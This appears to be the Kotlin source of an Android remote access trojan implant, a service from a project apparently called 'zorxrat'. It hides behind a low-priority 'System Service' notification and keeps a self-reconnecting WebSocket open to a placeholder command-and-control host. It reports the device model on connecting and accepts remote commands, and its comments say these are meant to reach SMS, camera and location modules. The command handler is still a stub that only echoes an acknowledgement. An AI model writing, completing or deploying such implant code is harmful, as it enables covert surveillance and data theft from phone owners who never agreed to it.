// target/app/src/main/java/com/zorxrat/target/CoreService.kt
package com.zorxrat.target

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.launch
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.WebSocket
import okhttp3.WebSocketListener
import java.util.concurrent.TimeUnit

class CoreService : Service() {

    companion object {
        const val ACTION_START = "com.zorxrat.target.START"
        const val ACTION_STOP = "com.zorxrat.target.STOP"
        private const val CHANNEL_ID = "zorx_core"
        private const val NOTIF_ID = 1337
        private const val WS_URL = "wss://YOUR_C2_HOST/ws"
    }

    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private val client = OkHttpClient.Builder()
        .pingInterval(30, TimeUnit.SECONDS)
        .retryOnConnectionFailure(true)
        .build()
    private var ws: WebSocket? = null

    override fun onCreate() {
        super.onCreate()
        createChannel()
        startForeground(NOTIF_ID, buildNotification())
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        when (intent?.action) {
            ACTION_STOP -> {
                ws?.close(1000, "stop")
                stopSelf()
                return START_NOT_STICKY
            }
            else -> connectWs()
        }
        return START_STICKY
    }

    private fun connectWs() {
        val req = Request.Builder().url(WS_URL).build()
        ws = client.newWebSocket(req, object : WebSocketListener() {
            override fun onOpen(webSocket: WebSocket, response: okhttp3.Response) {
                webSocket.send("""{"type":"hello","id":"${Build.MODEL}"}""")
            }
            override fun onMessage(webSocket: WebSocket, text: String) {
                scope.launch { handleCommand(text) }
            }
            override fun onFailure(webSocket: WebSocket, t: Throwable, response: okhttp3.Response?) {
                scope.launch {
                    kotlinx.coroutines.delay(5000)
                    connectWs()
                }
            }
        })
    }

    private fun handleCommand(raw: String) {
        // parse JSON command -> dispatch ke modul (sms/camera/location)
        // stub: kirim balik ack
        ws?.send("""{"type":"ack","raw":${raw.replace("\"", "\\\"")}}""")
    }

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(
                CHANNEL_ID, "System Service",
                NotificationManager.IMPORTANCE_LOW
            ).apply { setShowBadge(false) }
            (getSystemService(NotificationManager::class.java)).createNotificationChannel(ch)
        }
    }

    private fun buildNotification(): Notification =
        NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("System Service")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.stat_sys_download)
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .build()

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        ws?.close(1000, "destroy")
        scope.cancel()
        super.onDestroy()
    }
}
